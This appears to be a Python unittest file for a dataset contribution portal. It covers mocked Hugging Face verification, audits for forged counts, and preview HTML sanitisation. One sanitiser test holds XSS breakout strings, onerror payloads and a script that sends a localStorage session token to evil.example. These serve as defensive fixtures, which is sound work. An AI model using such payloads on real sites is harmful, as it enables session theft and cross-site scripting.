            mc_rev = "11d5e072e29f79a950026d925d611ef81c6ca38f"
            sha_a = "a" * 64
            sha_b = "b" * 64

            def _fake_urlopen(req, timeout=15):
                url = req.full_url if hasattr(req, "full_url") else str(req)
                if url.endswith("/api/datasets/org/OpenETA-ShareRUA"):
                    body = json.dumps({"private": False, "sha": mc_rev}).encode()
                elif url.endswith(f"/tree/{mc_rev}"):
                    body = json.dumps([
                        {"path": "LIBERO-Long", "type": "directory"},
                        {"path": "RoboCasa", "type": "directory"},
                        {"path": "OpenETA-ShareRUA.html", "type": "file"},
                        {"path": "contract.json", "type": "file"},
                    ]).encode()
                elif f"/tree/{mc_rev}/LIBERO-Long?recursive=true" in url:
                    body = json.dumps([
                        {"path": "LIBERO-Long/ETA0/eval-00000.parquet", "type": "file", "lfs": {"oid": sha_a}},
                    ]).encode()
                elif f"/tree/{mc_rev}/RoboCasa?recursive=true" in url:
                    body = json.dumps([
                        {"path": "RoboCasa/Kimi/eval-00000.parquet", "type": "file", "lfs": {"oid": sha_b}},
                    ]).encode()
                else:
                    raise AssertionError(f"Unexpected URL: {url}")

                class _Resp:
                    headers = {}
                    def read(self_inner):
                        return body
                    def __enter__(self_inner):
                        return self_inner
                    def __exit__(self_inner, *exc):
                        return False

                return _Resp()

            mc_errs: list[str] = []
            mc_warns: list[str] = []
            with mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen):
                mc_res = verify_hf_remote(
                    "org/OpenETA-ShareRUA",
                    None,
                    mc_errs,
                    mc_warns,
                    expected_parquet_shards=[
                        {"path": "LIBERO-Long/ETA0/eval-00000.parquet", "sha256": sha_a},
                        {"path": "RoboCasa/Kimi/eval-00000.parquet", "sha256": sha_b},
                    ],
                    storage_format="parquet",
                    hf_revision=mc_rev,
                )
            self.assertEqual(mc_errs, [])
            self.assertEqual(mc_res["parquet_shards_found"], 2)
            self.assertTrue(mc_res["parquet_sha256_match"])
            self.assertTrue(mc_res["review_html_found"])

        # 4. Host-path leakage caught by validate_dataset, while native CLI coding-agent system prompts pass cleanly
        with tempfile.TemporaryDirectory(prefix="sharerua_test_leak_") as td:
            td_p = Path(td)

            def _inject_agent_prompt_only(_i, row):
                row["messages"][0]["content"] = "You are Codex, an agent based on GPT-6. Follow the robot control tools."
                return row

            ok_agent_dir = self._clone_example(td_p, "codex_prompt_ok", {}, _inject_agent_prompt_only)
            ok_rep = validate_dataset(ok_agent_dir, write_report=False)
            self.assertEqual(ok_rep["status"], "PASS")
            self.assertTrue(ok_rep["checks"]["no_host_path_or_prompt_leakage"])

            def _inject_host_leak(_i, row):
                row["messages"][0]["content"] = "Inspect /data/captain/episodes/ep1/workspace/.codex/config."
                return row

            bad_dir = self._clone_example(td_p, "leak_case", {}, _inject_host_leak)
            leak_rep = validate_dataset(bad_dir, write_report=False)
            self.assertEqual(leak_rep["status"], "FAIL")
            self.assertFalse(leak_rep["checks"]["no_host_path_or_prompt_leakage"])
            self.assertTrue(any("local host path" in e for e in leak_rep["errors"]))

        # 5. Soft yellow warnings on oversized (>8 MiB) / >5-episode preview HTML (never hard ERROR)
        fake_eps = [{"uid": f"ep_{i}", "turns": [{"user_text": "obs", "images": []}]} for i in range(6)]
        padding = " " * (8 * 1024 * 1024 + 65536)
        payload_json = json.dumps({"meta": {"cameras": ["front"]}, "episodes": fake_eps})
        fake_html = f"<script>const PAYLOAD = {payload_json};\nconst $ = x => x;{padding}</script>"
        errs: list[str] = []
        warns: list[str] = []
        summary = inspect_review_html(fake_html, ["front"], errs, warns, "big.html")
        self.assertEqual(errs, [])
        self.assertGreater(summary["size_mib"], 8.0)
        self.assertTrue(any(">8 MiB" in w for w in warns))
        self.assertTrue(any("embeds 6 episodes" in w for w in warns))

        # 6. Custom + Adapter missing HF preview HTML produces a clear GitHub Actions / PR prompt
        from portal.scripts.audit_pr import format_audit_markdown

        ca_md = format_audit_markdown(
            {
                "status": "PASS",
                "slug": "openeta_demo",
                "title": "OpenETA Demo",
                "benchmark_id": "custom_openeta",
                "source_track": "native_agentic",
                "contribution_type": "new_dataset",
                "storage_format": "custom_adapter",
                "dataset_split": "eval",
                "hf_dataset_id": "org/OpenETA-ShareRUA",
                "hf_review_url": None,
                "preview_filename": "OpenETA-ShareRUA.html",
                "reported_episodes": 4,
                "reported_supervised_turns": 142,
                "size_mib": 0.01,
                "errors": [],
                "warnings": [],
            }
        )
        self.assertIn("Missing `OpenETA-ShareRUA.html` at HF repo root", ca_md)
        self.assertIn("attach it to the PR page", ca_md)

    def test_out_dir_never_deletes_foreign_files(self) -> None:
        from datakit.scripts.parquet_io import pack_dataset_to_parquet, pyarrow_available

        with tempfile.TemporaryDirectory(prefix="sharerua_test_outdir_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")
            staging = self._clone_example(td_p / "demo_lab_out", "staging", {"slug": "demo_lab_out", "is_example": False, "review_html_path": None, "hf_dataset_id": "demo-lab/out"})

            def snapshot(root: Path) -> dict[str, bytes]:
                return {str(p.relative_to(root)): p.read_bytes() for p in sorted(root.rglob("*")) if p.is_file()}

            foreign = td_p / "foreign"
            (foreign / "data").mkdir(parents=True)
            (foreign / "data" / "precious.txt").write_text("keep me", encoding="utf-8")
            (foreign / "README.md").write_text("my project", encoding="utf-8")
            other_pack = td_p / "other_pack"
            other_pack.mkdir()
            (other_pack / "submission.json").write_text('{"slug": "someone_else"}', encoding="utf-8")
            raw_copy = td_p / "raw_copy"
            shutil.copytree(staging, raw_copy)
            cases = [(foreign, "legacy_jsonl"), (foreign, "parquet"), (other_pack, "parquet"), (raw_copy, "parquet")]
            for out_dir, fmt in cases:
                if fmt == "parquet" and not pyarrow_available():
                    continue
                with self.subTest(out_dir=out_dir.name, fmt=fmt):
                    before = snapshot(out_dir)
                    with self.assertRaises(FileExistsError):
                        pack_submission(staging.parent, repo_root=fake_repo, output_format=fmt, hf_out_dir=out_dir)
                    self.assertEqual(snapshot(out_dir), before)

            if not pyarrow_available():
                return
            # A new directory works, and packing the same dataset into it again replaces its own shards only.
            fresh = td_p / "fresh"
            for _ in range(2):
                pack_submission(staging.parent, repo_root=fake_repo, output_format="parquet", hf_out_dir=fresh)
            shards = sorted(p.name for p in (fresh / "data").iterdir())
            self.assertTrue(shards and all(n.endswith(".parquet") for n in shards), shards)

            (fresh / "data" / "notes.csv").write_text("a,b", encoding="utf-8")
            before = snapshot(fresh)
            with self.assertRaisesRegex(FileExistsError, "notes.csv"):
                pack_dataset_to_parquet(staging, fresh)
            self.assertEqual(snapshot(fresh), before)

    def test_portal_publishes_preview_data_but_never_contributor_markup(self) -> None:
        from datakit.scripts.build_review import REVIEW_PAYLOAD_RE, render_review_html, rerender_review_html
        from portal.scripts.build_site import _publish_review

        image = "data:image/png;base64,iVBORw0KGgo="
        breakout = "</script><script>alert(1)</script><!--<script>"
        payload = {
            "meta": {"title": breakout},
            "stats": {},
            "contract": {},
            "episodes": [
                {
                    "uid": "ep __PAYLOAD_JSON__",
                    "task": breakout,
                    "num_turns": "<img src=x onerror=alert(2)>",
                    "turns": [
                        {
                            "images": [{"camera": "front", "data": image}, {"camera": "x", "data": 'x" onerror="alert(3)'}],
                            "post_images": [{"camera": "y", "data": "https://evil.example/track.png"}],
                        }
                    ],
                }
            ],
        }
        blob = json.dumps(payload).replace("</", "<\\/")
        hostile = (
            "<script>fetch('https://evil.example/'+localStorage.getItem('giscus-session'))</script>"
            f"<script>const PAYLOAD = {blob};\nconst $ = id => id;\nstealSession()</script>"
        )
        safe = rerender_review_html(hostile)
        self.assertIsNotNone(safe)
        self.assertNotIn("localStorage", safe)
        self.assertNotIn("stealSession", safe)
        self.assertNotIn("evil.example", safe)
        self.assertEqual(safe.lower().count("<script"), render_review_html("t", {}).lower().count("<script"))
        self.assertIn("<title>&lt;/script&gt;", safe)
        kept = json.loads(REVIEW_PAYLOAD_RE.search(safe).group(1))
        self.assertEqual(kept["episodes"][0]["uid"], "ep __PAYLOAD_JSON__")
        self.assertEqual(kept["episodes"][0]["task"], breakout)
        self.assertEqual([im["data"] for im in kept["episodes"][0]["turns"][0]["images"]], [image, ""])
        self.assertEqual(kept["episodes"][0]["turns"][0]["post_images"][0]["data"], "")

        # Every value the template puts into markup is escaped, including the ones expected to be numbers.
        for raw in ("${im.data}", "${ep.num_turns}", "${ep.supervised_turns}", "${t.turn_number}", "${t.rationale_words}", "${t.assistant_msg_index}", "${totalT}"):
            self.assertNotIn(raw, safe)

        with tempfile.TemporaryDirectory(prefix="sharerua_test_preview_") as td:
            dest = Path(td) / "x.html"
            for unusable in ("<script>alert(1)</script>", "const PAYLOAD = {bad};\nconst $", 'const PAYLOAD = {"meta": {}, "episodes": [1]};\nconst $'):
                with self.assertRaises(ValueError):
                    _publish_review(unusable, dest)
                self.assertFalse(dest.exists())

        portal_html = (REPO_ROOT / "portal" / "site" / "index.html").read_text(encoding="utf-8")
        previews = [part.split(">", 1)[0] for part in portal_html.split("<iframe")[1:] if "iframeSrc" in part.split(">", 1)[0]]
        self.assertEqual(len(previews), 3)
        self.assertTrue(all('sandbox="${PREVIEW_SANDBOX}"' in tag for tag in previews), previews)
        policy = portal_html.split("const PREVIEW_SANDBOX = '", 1)[1].split("'", 1)[0]
        self.assertNotIn("allow-same-origin", policy)

    @staticmethod
    def _fake_hf(hf_dir: Path, seen: list | None = None, honor_range: bool = True, tree_ok: bool = True):
        """Serve hf_dir like the Hugging Face API, including byte ranges."""
        import hashlib
        import urllib.error
        from urllib.parse import unquote

        def tree_item(path: Path) -> dict:
            oid = hashlib.sha256(path.read_bytes()).hexdigest()
            return {"path": path.relative_to(hf_dir).as_posix(), "type": "file", "lfs": {"oid": oid}}

        def respond(body: bytes, headers: dict | None = None):
            resp = io.BytesIO(body)
            resp.headers = headers or {}
            return resp

        def fake_open(req, timeout=None):
            if seen is not None:
                seen.append(req)
            url = req.full_url
            if "/resolve/" in url:
                body = (hf_dir / unquote(url.split("/resolve/", 1)[1].split("/", 1)[1])).read_bytes()
                spec = req.get_header("Range")
                if not spec or not honor_range:
                    return respond(body)
                first, _, last = spec[len("bytes="):].partition("-")
                start = int(first) if first else max(0, len(body) - int(last))
                end = min(len(body) - 1, int(last)) if first else len(body) - 1
                return respond(body[start : end + 1], {"Content-Range": f"bytes {start}-{end}/{len(body)}"})
            if "/tree/" not in url:
                return respond(b'{"private": false}')
            if not tree_ok:
                raise urllib.error.HTTPError(url, 429, "Too Many Requests", {}, None)
            if url.endswith("?recursive=true"):
                items = [tree_item(p) for p in sorted((hf_dir / "data").rglob("*")) if p.is_file()]
            else:
                items = [tree_item(p) if p.is_file() else {"path": p.name, "type": "directory"} for p in sorted(hf_dir.iterdir())]
            return respond(json.dumps(items).encode())

        return patch("portal.scripts.verify_content.urllib.request.urlopen", side_effect=fake_open)

    def _staged_for_content_check(self, td_p: Path, fmt: str) -> tuple[Path, Path, Path]:
        fake_repo = td_p / "repo"
        (fake_repo / "contributions").mkdir(parents=True)
        shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")
        staging = self._clone_example(
            td_p / "demo_lab_counts",
            "staging",
            {"slug": "demo_lab_counts", "is_example": False, "review_html_path": None, "hf_dataset_id": "demo-lab/counts", "dataset_split": "train"},
        )
        contrib_dir = pack_submission(staging.parent, repo_root=fake_repo, output_format=fmt, max_review_episodes=2)
        return fake_repo, contrib_dir, staging if fmt == "legacy_jsonl" else staging.parent / "hf_dataset"

    def _assert_forged_counts_fail(self, fake_repo: Path, contrib_dir: Path, hf_dir: Path) -> None:
        report_path = contrib_dir / "validation_report.json"
        honest = report_path.read_text(encoding="utf-8")
        with self._fake_hf(hf_dir):
            plain = audit_contribution(contrib_dir, fake_repo, verify_hf=True)
            checked = audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)
        self.assertEqual(plain["status"], "PASS", plain["errors"])
        self.assertTrue(any("--verify-content" in w for w in plain["warnings"]))
        self.assertEqual(checked["status"], "PASS", checked["errors"])
        self.assertTrue(checked["content_verification"]["ok"])
        self.assertEqual(checked["content_verification"]["rows"], 2)
        for key, label in (("episodes", "episodes"), ("supervised_turns", "supervised turns")):
            with self.subTest(forged=key):
                forged = json.loads(honest)
                forged["stats"][key] = 100000
                report_path.write_text(json.dumps(forged), encoding="utf-8")
                with self._fake_hf(hf_dir):
                    res = audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)
                self.assertEqual(res["status"], "FAIL")
                self.assertTrue(any(f"100000 {label}" in e for e in res["errors"]), res["errors"])
        # Windowed datasets report physical episodes plus the hosted row count as windows.
        for episodes, windows, expected in ((1, 2, "PASS"), (3, 2, "FAIL"), (1, 3, "FAIL")):
            with self.subTest(episodes=episodes, windows=windows):
                report = json.loads(honest)
                report["stats"].update(episodes=episodes, windows=windows, unique_layouts=1)
                report_path.write_text(json.dumps(report), encoding="utf-8")
                with self._fake_hf(hf_dir):
                    res = audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)
                self.assertEqual(res["status"], expected, res["errors"])
        report_path.write_text(honest, encoding="utf-8")

        # If Hugging Face cannot be fully checked the audit fails instead of passing with a warning.
        with self._fake_hf(hf_dir, tree_ok=False):
            res = audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)
        self.assertTrue(any("volume is unverified" in e for e in res["errors"]), res["errors"])

    def test_audit_counts_hosted_jsonl_and_binds_receipt_to_contract(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_count_jsonl_") as td:
            fake_repo, contrib_dir, hf_dir = self._staged_for_content_check(Path(td), "legacy_jsonl")
            self._assert_forged_counts_fail(fake_repo, contrib_dir, hf_dir)

            contract_path = contrib_dir / "contract.json"
            contract_path.write_text(contract_path.read_text(encoding="utf-8") + "\n", encoding="utf-8")
            res = audit_contribution(contrib_dir, fake_repo)
            self.assertTrue(any("contract.json was changed after" in e for e in res["errors"]), res["errors"])

    def test_audit_counts_hosted_parquet_and_revalidates_sample(self) -> None:
        from datakit.scripts.parquet_io import build_arrow_schema, pyarrow_available

        if not pyarrow_available():
            self.skipTest("pyarrow not installed")
        try:
            import PIL  # noqa: F401
        except ImportError:
            self.skipTest("Pillow not installed")

        import os
        import pyarrow as pa
        import pyarrow.parquet as pq

        with tempfile.TemporaryDirectory(prefix="sharerua_test_count_pq_") as td:
            fake_repo, contrib_dir, hf_dir = self._staged_for_content_check(Path(td), "parquet")
            self._assert_forged_counts_fail(fake_repo, contrib_dir, hf_dir)

            with self._fake_hf(hf_dir, honor_range=False):
                res = audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)
            self.assertTrue(any("Could not verify the data" in e for e in res["errors"]), res["errors"])

            # Downloads redirect to a CDN, so the token may only be sent as an unredirected header.
            seen: list = []
            with patch.dict(os.environ, {"HF_TOKEN": "hf_test_secret_123"}), self._fake_hf(hf_dir, seen=seen):
                res = audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)
            self.assertEqual(res["status"], "PASS", res["errors"])
            ranged = [r for r in seen if r.get_header("Range")]
            self.assertTrue(ranged)
            self.assertTrue(all("Authorization" not in r.headers for r in ranged))
            self.assertTrue(all(r.unredirected_hdrs.get("Authorization") for r in ranged))

            report_path = contrib_dir / "validation_report.json"
            shard = next((hf_dir / "data").glob("*.parquet"))
            rows = pq.read_table(shard).to_pylist()

            def rewrite(new_rows: list[dict]) -> dict:
                """Host edited rows while keeping a receipt whose shard hash matches them."""
                import hashlib

                pq.write_table(pa.Table.from_pylist(new_rows, schema=build_arrow_schema()), shard, compression="zstd")
                report = json.loads(report_path.read_text(encoding="utf-8"))
                report["parquet_shards"][0]["sha256"] = hashlib.sha256(shard.read_bytes()).hexdigest()
                report_path.write_text(json.dumps(report), encoding="utf-8")
                with self._fake_hf(hf_dir):
                    return audit_contribution(contrib_dir, fake_repo, verify_hf=True, verify_content=True)

            # A row without an explicit supervise list counts every assistant turn, as in validate.py.
            res = rewrite([{**rows[0], "supervise": None}, *rows[1:]])
            self.assertEqual(res["status"], "PASS", res["errors"])

            res = rewrite([{**r, "images": [{**im, "bytes": b"not-a-valid-image"} for im in r["images"]]} for r in rows])
            self.assertTrue(any("Re-validating" in e for e in res["errors"]), res["errors"])

    def test_dual_affiliation_0_8_credit_and_team_members_roster(self) -> None:
        from portal.scripts.build_site import build_site_catalog

        with tempfile.TemporaryDirectory() as tmp:
            fake_repo = Path(tmp) / "repo"
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")
            (fake_repo / "portal" / "site").mkdir(parents=True, exist_ok=True)
            (fake_repo / "portal" / "registry" / "verified.json").write_text(
                json.dumps({"schema_version": "sharerua.verified.v1", "collection_url": "https://huggingface.co/shareRUA", "entries": {}}),
                encoding="utf-8",
            )
            (fake_repo / "portal" / "registry" / "teams.json").write_text(
                json.dumps(
                    {
                        "schema_version": "sharerua.teams.v1",
                        "teams": {
                            "Core Team": {
                                "members": [
                                    {"name": "Alice", "github": "alice"},
                                    {"name": "Bob", "github": "bob"},
                                ]
                            }
                        },
                    }
                ),
                encoding="utf-8",
            )

            def _add_contrib(slug: str, benchmark: str, contributors: list[dict], episodes: int = 100) -> None:
                cdir = fake_repo / "contributions" / slug
                cdir.mkdir(parents=True, exist_ok=True)
                shutil.copy2(EXAMPLE_DIR / "contract.json", cdir / "contract.json")
                sub = {
                    "schema_version": "sharerua.submission.v1",
                    "slug": slug,
                    "title": f"Dataset {slug}",
                    "benchmark_id": benchmark,
                    "source_track": "native_agentic",
                    "cot_source": "native",
                    "contribution_type": "new_dataset",
                    "contributors": contributors,
                    "hf_dataset_id": f"demo/{slug}",
                    "license": "Apache-2.0",
                    "holdout_verified": True,
                    "dataset_split": "train",
                    "submitted_at": "2026-12-01",
                    "dataset_meta": {"data_origin": "evaluation_rollout"},
                }
                rep = {
                    "schema_version": "sharerua.validation.v1",
                    "status": "PASS",
                    "storage_format": "parquet",
                    "stats": {
                        "episodes": episodes,
                        "supervised_turns": episodes * 20,
                        "unique_layouts": episodes,
                    },
                }
                (cdir / "submission.json").write_text(json.dumps(sub), encoding="utf-8")
                (cdir / "validation_report.json").write_text(json.dumps(rep), encoding="utf-8")

            # Dual-affiliated individual ("StarVLA / MSRA") should split into StarVLA Community + MSRA at 0.8x each
            _add_contrib(
                "dual_org_ds",
                "libero",
                [{"name": "Sicheng Xie", "github": "dannyXSC", "affiliation": "StarVLA / MSRA"}],
                episodes=100,
            )
            # Single-org baseline with identical stats on another benchmark for exact 0.8x comparison
            _add_contrib(
                "single_org_ds",
                "robodojo",
                [{"name": "Solo Author", "github": "solo", "affiliation": "Solo Lab"}],
                episodes=100,
            )
            # Collective team combining teams.json + submission.json members (deduped)
            _add_contrib(
                "team_ds",
                "robotwin",
                [
                    {
                        "name": "Core Team",
                        "github": "core-org",
                        "affiliation": "Core Lab",
                        "members": [{"name": "Bob", "github": "bob"}, {"name": "Carol", "github": "carol"}],
                    }
                ],
                episodes=100,
            )

            cat = build_site_catalog(fake_repo, fetch_reviews=False, fetch_impact=False)
            orgs = {o["affiliation"]: o for o in cat["organizations"]}
            contribs = {c["name"]: c for c in cat["contributors"]}

            # 1. Dual affiliation splits cleanly and applies exact 0.8x credit on each side
            self.assertIn("MSRA", orgs)
            self.assertIn("StarVLA Community", orgs)
            self.assertNotIn("StarVLA / MSRA", orgs)
            solo_score = orgs["Solo Lab"]["contribution_score"]
            self.assertAlmostEqual(orgs["MSRA"]["contribution_score"], round(solo_score * 0.8, 2), places=1)
            self.assertAlmostEqual(orgs["StarVLA Community"]["contribution_score"], round(solo_score * 0.8, 2), places=1)
            self.assertEqual(orgs["MSRA"]["datasets"], 1)
            self.assertEqual(orgs["StarVLA Community"]["datasets"], 1)

            # 2. Team roster merges teams.json + submission.json and expands org people / member_count
            self.assertEqual([m["name"] for m in contribs["Core Team"]["team_members"]], ["Alice", "Bob", "Carol"])
            self.assertEqual(orgs["Core Lab"]["member_count"], 3)
            self.assertEqual([p["name"] for p in orgs["Core Lab"]["people"]], ["Alice", "Bob", "Carol"])

    def test_raw_offline_vla_rejected_and_rua_scope_shown(self) -> None:
        from datakit.scripts.validate import file_sha256
        from portal.scripts.audit_pr import audit_contribution, format_audit_markdown

        with tempfile.TemporaryDirectory(prefix="sharerua_test_rua_scope_") as td:
            td_p = Path(td)

            # 1. Raw action-only offline VLA (offline_demo_converted + cot_source=none + direct_action) fails validate_dataset
            raw_vla_dir = self._clone_example(
                td_p,
                "raw_vla_none",
                {
                    "is_example": False,
                    "source_track": "offline_demo_converted",
                    "cot_source": "none",
                    "dataset_meta": {
                        "data_origin": "public_dataset_conversion",
                        "rollout_method": "lerobot_chunks",
                        "cot_pattern": "none_direct_action",
                        "execution_paradigm": "direct_action",
                    },
                },
            )
            rep_raw = validate_dataset(raw_vla_dir, write_report=False)
            self.assertEqual(rep_raw["status"], "FAIL")
            self.assertTrue(any("not raw action-only VLA/teleop demos" in e for e in rep_raw["errors"]))

            # 2. Spoofed retrospective_synthetic with 0 actual <think> turns also fails validate_dataset
            def _strip_think(_i, row):
                for m in row["messages"]:
                    if m["role"] == "assistant" and isinstance(m.get("content"), str):
                        m["content"] = '{"actions": [[0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 1.0]]}'
                        m.pop("reasoning_content", None)
                return row

            spoof_dir = self._clone_example(
                td_p,
                "spoof_cot",
                {
                    "is_example": False,
                    "source_track": "offline_demo_converted",
                    "cot_source": "retrospective_synthetic",
                },
                _strip_think,
            )
            rep_spoof = validate_dataset(spoof_dir, write_report=False)
            self.assertEqual(rep_spoof["status"], "FAIL")
            self.assertTrue(any("contains 0 assistant turns with <think>" in e for e in rep_spoof["errors"]))

            # 3. Native agentic with cot_source=none still passes validate_dataset cleanly
            native_dir = self._clone_example(
                td_p,
                "native_ok",
                {
                    "is_example": False,
                    "source_track": "native_agentic",
                    "cot_source": "none",
                    "dataset_meta": {
                        "data_origin": "evaluation_rollout",
                        "rollout_method": "native_policy",
                        "cot_pattern": "none_direct_action",
                        "execution_paradigm": "direct_action",
                    },
                },
            )
            rep_native = validate_dataset(native_dir, write_report=False)
            self.assertEqual(rep_native["status"], "PASS")

            # 4. audit_contribution blocks a Custom + Adapter wrapper around raw offline VLA and prints RUA Scope Check
            adapter_dir = td_p / "raw_lerobot_adapter"
            adapter_dir.mkdir()
            sub = json.loads((raw_vla_dir / "submission.json").read_text(encoding="utf-8"))
            sub["slug"] = "raw_lerobot_adapter"
            sub["hf_dataset_id"] = "someone/raw-lerobot-vla"
            (adapter_dir / "submission.json").write_text(json.dumps(sub), encoding="utf-8")
            (adapter_dir / "contract.json").write_text((raw_vla_dir / "contract.json").read_text(encoding="utf-8"), encoding="utf-8")
            (adapter_dir / "converter.py").write_text("# sample adapter\n", encoding="utf-8")
            fake_rep = validate_dataset(native_dir, write_report=False)
            fake_rep["storage_format"] = "custom_adapter"
            fake_rep["validation_scope"] = "sample_verified"
            fake_rep["hashes"]["submission_json_sha256"] = file_sha256(adapter_dir / "submission.json")
            fake_rep["hashes"]["contract_json_sha256"] = file_sha256(adapter_dir / "contract.json")
            (adapter_dir / "validation_report.json").write_text(json.dumps(fake_rep), encoding="utf-8")

            audit = audit_contribution(adapter_dir, REPO_ROOT, verify_hf=False)
            self.assertEqual(audit["status"], "FAIL")
            self.assertEqual(audit["rua_scope_check"]["status"], "REJECTED_RAW_VLA")
            self.assertTrue(any("Custom + Adapter (zero re-upload) is only for upstream" in e for e in audit["errors"]))
            md = format_audit_markdown(audit)
            self.assertIn("**RUA Scope Check**: ❌ Raw action-only VLA/teleop demo", md)


if __name__ == "__main__":
    unittest.main()
